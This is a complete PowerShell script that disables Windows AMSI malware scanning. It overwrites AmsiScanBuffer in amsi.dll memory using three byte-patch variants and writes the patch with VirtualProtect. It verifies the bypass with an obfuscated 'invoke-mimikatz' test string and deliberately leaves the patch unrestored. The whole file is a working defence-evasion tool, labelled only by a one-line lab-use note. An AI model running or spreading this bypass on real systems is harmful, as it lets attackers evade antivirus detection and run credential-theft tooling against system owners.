#Requires -Version 5.1
<#
.SYNOPSIS
    Applies a AMSI memory patch in the current PowerShell process.

.DESCRIPTION
    Implements the three AmsiScanBuffer patch strategies from White Knight Labs'
    "AMSI Memory Patching Refrain" article:

      Entry   mov eax,0; ret at AmsiScanBuffer entry.
      Branch  JE -> JMP in the parameter-validation path.
      Deep    Overwrite the post-CFG JMP + MOV EAX,0x80070057 with
              mov dword ptr [rbp],0.
              
.PARAMETER Variant
    Entry (default), Branch, or Deep.

.PARAMETER AllowDeepPatch
    Required for -Variant Deep. The Deep patch depends on the caller's RBP/stack
    layout and can corrupt memory if the local amsi.dll build differs.

.PARAMETER Verify
    Run a host-level probe before and after patching. Requires a positive
    baseline where the host probe is blocked before the patch.

.EXAMPLE
    & .\bypass.ps1 -Variant Entry -Verify

.EXAMPLE
    & .\bypass.ps1 -Variant Branch -Verify

.EXAMPLE
    & .\bypass.ps1 -Variant Deep -AllowDeepPatch -Verify

.NOTES
    Use only in an authorized lab or test environment. 
#>

[CmdletBinding()]
param(
    [ValidateSet('Entry', 'Branch', 'Deep')]
    [string]$Variant = 'Entry',

    [switch]$AllowDeepPatch,

    [switch]$Verify
)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'


$testString = -join ([char[]](
    0x69, 0x6E, 0x76, 0x6F, 0x6B, 0x65, 0x2D, 0x6D,
    0x69, 0x6D, 0x69, 0x6B, 0x61, 0x74, 0x7A
))

$nativeSource = @'
using System;
using System.ComponentModel;
using System.Runtime.InteropServices;

public static class AmsiBypassNative
{
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    public static extern IntPtr LoadLibrary(string lpFileName);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    public static extern IntPtr GetModuleHandle(string lpModuleName);

    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, ExactSpelling = true, SetLastError = true)]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool VirtualProtect(
        IntPtr lpAddress,
        UIntPtr dwSize,
        uint flNewProtect,
        out uint lpflOldProtect);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool FlushInstructionCache(
        IntPtr hProcess,
        IntPtr lpBaseAddress,
        UIntPtr dwSize);

    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();

    public static byte[] ReadBytes(IntPtr address, int count)
    {
        byte[] data = new byte[count];
        Marshal.Copy(address, data, 0, count);
        return data;
    }

    public static void WriteBytes(IntPtr address, byte[] data)
    {
        UIntPtr size = (UIntPtr)(uint)data.Length;
        uint oldProtect;

        if (!VirtualProtect(address, size, 0x04, out oldProtect))
        {
            throw new Win32Exception(
                Marshal.GetLastWin32Error(),
                "VirtualProtect(PAGE_READWRITE) failed");
        }

        try
        {
            Marshal.Copy(data, 0, address, data.Length);
            FlushInstructionCache(GetCurrentProcess(), address, size);
        }
        finally
        {
            uint ignored;
            if (!VirtualProtect(address, size, oldProtect, out ignored))
            {
                throw new Win32Exception(
                    Marshal.GetLastWin32Error(),
                    "VirtualProtect(restore) failed");
            }
        }
    }
}
'@

if (-not ('AmsiBypassNative' -as [type])) {
    Add-Type -TypeDefinition $nativeSource -Language CSharp -ErrorAction Stop
}

function Format-Bytes {
    param([byte[]]$Bytes)

    if ($null -eq $Bytes -or $Bytes.Length -eq 0) {
        return '(none)'
    }

    $hex = foreach ($b in $Bytes) {
        '{0:X2}' -f $b
    }

    return ($hex -join ' ')
}

function Invoke-HostProbe {
    param([string]$Text)

    $escaped = $Text.Replace("'", "''")
    $expression = "Write-Host '" + $escaped + "'"

    try {
        $output = Invoke-Expression -Command $expression -ErrorAction Stop 6>&1

        return [pscustomobject]@{
            Succeeded    = $true
            Output       = (($output | ForEach-Object { [string]$_ }) -join "`n")
            ErrorMessage = $null
        }
    }
    catch {
        return [pscustomobject]@{
            Succeeded    = $false
            Output       = $null
            ErrorMessage = $_.Exception.Message
        }
    }
}

function Test-BytesAt {
    param(
        [byte[]]$Bytes,
        [int]$Offset,
        [byte[]]$Pattern
    )

    if ($Offset -lt 0 -or ($Offset + $Pattern.Length) -gt $Bytes.Length) {
        return $false
    }

    for ($i = 0; $i -lt $Pattern.Length; $i++) {
        if ($Bytes[$Offset + $i] -ne $Pattern[$i]) {
            return $false
        }
    }

    return $true
}

function Test-ErrorMov {
    param(
        [byte[]]$Bytes,
        [int]$Offset
    )

    $movEax = [byte[]](0xB8, 0x57, 0x00, 0x07, 0x80)
    $movEcx = [byte[]](0xC7, 0xC0, 0x57, 0x00, 0x07, 0x80)

    $isErrorMov = Test-BytesAt -Bytes $Bytes -Offset $Offset -Pattern $movEax
    if (-not $isErrorMov) {
        $isErrorMov = Test-BytesAt -Bytes $Bytes -Offset $Offset -Pattern $movEcx
    }

    return $isErrorMov
}

function Find-BranchPatch {
    param([byte[]]$Bytes)

    $max = [Math]::Min($Bytes.Length - 6, 0x200)

    for ($i = 0; $i -lt $max; $i++) {
        if ($Bytes[$i] -eq 0x74) {
            $rel = [int]$Bytes[$i + 1]
            if ($rel -ge 0x80) { $rel -= 0x100 }
            $target = $i + 2 + $rel

            if ($target -ge 0 -and ($target + 5) -le $Bytes.Length) {
                if (Test-ErrorMov -Bytes $Bytes -Offset $target) {
                    return [pscustomobject]@{
                        Offset         = $i
                        OriginalLength = 1
                        Bytes          = [byte[]]@(0xEB)
                        Description    = 'ShortJE -> unconditional JMP to E_INVALIDARG path'
                    }
                }
            }
        }

        if ($Bytes[$i] -eq 0x0F -and $Bytes[$i + 1] -eq 0x84) {
            if (($i + 6) -le $Bytes.Length) {
                $rel32 = [BitConverter]::ToInt32($Bytes, $i + 2)
                $target = $i + 6 + $rel32

                if ($target -ge 0 -and ($target + 5) -le $Bytes.Length) {
                    if (Test-ErrorMov -Bytes $Bytes -Offset $target) {
                        $newRel = $target - ($i + 5)
                        $newBytes = [byte[]](0x00, 0x00, 0x00, 0x00, 0x00, 0x00)
                        $newBytes[0] = 0xE9
                        [BitConverter]::GetBytes([int]$newRel).CopyTo($newBytes, 1)
                        $newBytes[5] = 0x90

                        return [pscustomobject]@{
                            Offset         = $i
                            OriginalLength = 6
                            Bytes          = $newBytes
                            Description    = 'NearJE -> unconditional JMP to E_INVALIDARG path'
                        }
                    }
                }
            }
        }
    }

    return $null
}

function Find-DeepPatch {
    param([byte[]]$Bytes)

    $pattern = [byte[]](0xEB, 0x05, 0xB8, 0x57, 0x00, 0x07, 0x80)

    for ($i = 0; $i -le ($Bytes.Length - $pattern.Length); $i++) {
        if (Test-BytesAt -Bytes $Bytes -Offset $i -Pattern $pattern) {
            return [pscustomobject]@{
                Offset         = $i
                OriginalLength = 7
                Bytes          = [byte[]](0xC7, 0x45, 0x00, 0x00, 0x00, 0x00, 0x00)
                Description    = 'Post-CFG JMP + MOV EAX,E_INVALIDARG -> MOV DWORD PTR [RBP],0'
            }
        }
    }

    return $null
}

function Get-PatchPlan {
    param(
        [string]$VariantName,
        [byte[]]$FunctionBytes
    )

    switch ($VariantName) {
        'Entry' {
            return [pscustomobject]@{
                Offset         = 0
                OriginalLength = 6
                Bytes          = [byte[]](0xB8, 0x00, 0x00, 0x00, 0x00, 0xC3)
                Description    = 'mov eax,0; ret at AmsiScanBuffer entry'
            }
        }

        'Branch' {
            $branch = Find-BranchPatch -Bytes $FunctionBytes
            if ($null -eq $branch) {
                throw 'No JE targeting the E_INVALIDARG path was found in the first 0x200 bytes of AmsiScanBuffer.'
            }
            return $branch
        }

        'Deep' {
            $deep = Find-DeepPatch -Bytes $FunctionBytes
            if ($null -eq $deep) {
                throw 'No JMP + MOV EAX,0x80070057 sequence was found in the first 0x300 bytes of AmsiScanBuffer.'
            }
            return $deep
        }
    }
}

if ($Variant -eq 'Deep' -and -not $AllowDeepPatch) {
    throw 'The Deep variant requires -AllowDeepPatch. It depends on the caller stack layout and can corrupt the process.'
}

Write-Host '=== Persistent AMSI Bypass ==='
Write-Host ('PowerShell version : {0}' -f $PSVersionTable.PSVersion)
Write-Host ('Process is 64-bit  : {0}' -f [Environment]::Is64BitProcess)
Write-Host ('Target PID         : {0}' -f $PID)
Write-Host ('Variant            : {0}' -f $Variant)
Write-Host ('Verify             : {0}' -f [bool]$Verify)
Write-Host ''

if ($Verify) {
    $baseline = Invoke-HostProbe -Text $testString
    if ($baseline.Succeeded) {
        Write-Warning 'Baseline host probe was not blocked. Verification may be inconclusive because AMSI did not detect the test string before patching.'
    }
    else {
        Write-Host 'Baseline host probe: blocked (AMSI active)'
    }
}

$amsiModule = [AmsiBypassNative]::GetModuleHandle('amsi.dll')
if ($amsiModule -eq [IntPtr]::Zero) {
    $amsiModule = [AmsiBypassNative]::LoadLibrary('amsi.dll')
    if ($amsiModule -eq [IntPtr]::Zero) {
        throw 'Could not load amsi.dll.'
    }
}

$scanAddress = [AmsiBypassNative]::GetProcAddress($amsiModule, 'AmsiScanBuffer')
if ($scanAddress -eq [IntPtr]::Zero) {
    throw 'Could not resolve AmsiScanBuffer.'
}

$functionBytes = [AmsiBypassNative]::ReadBytes($scanAddress, 0x300)
$plan = Get-PatchPlan -VariantName $Variant -FunctionBytes $functionBytes
$patchAddress = [IntPtr]::Add($scanAddress, [int]$plan.Offset)
$originalBytes = [AmsiBypassNative]::ReadBytes($patchAddress, [int]$plan.OriginalLength)
$patchBytes = [byte[]]$plan.Bytes

Write-Host ('AmsiScanBuffer     : 0x{0:X16}' -f $scanAddress.ToInt64())
Write-Host ('Patch location     : AmsiScanBuffer+0x{0:X}' -f $plan.Offset)
Write-Host ('Description        : {0}' -f $plan.Description)
Write-Host ('Original bytes     : {0}' -f (Format-Bytes $originalBytes))
Write-Host ('Patch bytes        : {0}' -f (Format-Bytes $patchBytes))

[AmsiBypassNative]::WriteBytes($patchAddress, $patchBytes)

$afterBytes = [AmsiBypassNative]::ReadBytes($patchAddress, $patchBytes.Length)
if ((Format-Bytes $afterBytes) -ne (Format-Bytes $patchBytes)) {
    throw 'Patch verification failed: memory contents do not match the requested patch.'
}

Write-Host ('After patch        : {0}' -f (Format-Bytes $afterBytes))
Write-Host ''
Write-Host 'AMSI bypass is now active in this PowerShell process.'
Write-Host 'The patch is intentionally not restored. It persists until this process exits.'
Write-Host 'Other PowerShell processes are unaffected.'

if ($Verify) {
    $after = Invoke-HostProbe -Text $testString
    if ($after.Succeeded) {
        Write-Host ('After-patch host   : EXECUTED Output={0}' -f $after.Output)
    }
    else {
        Write-Host ('After-patch host   : NOT EXECUTED: {0}' -f $after.ErrorMessage)
    }
}
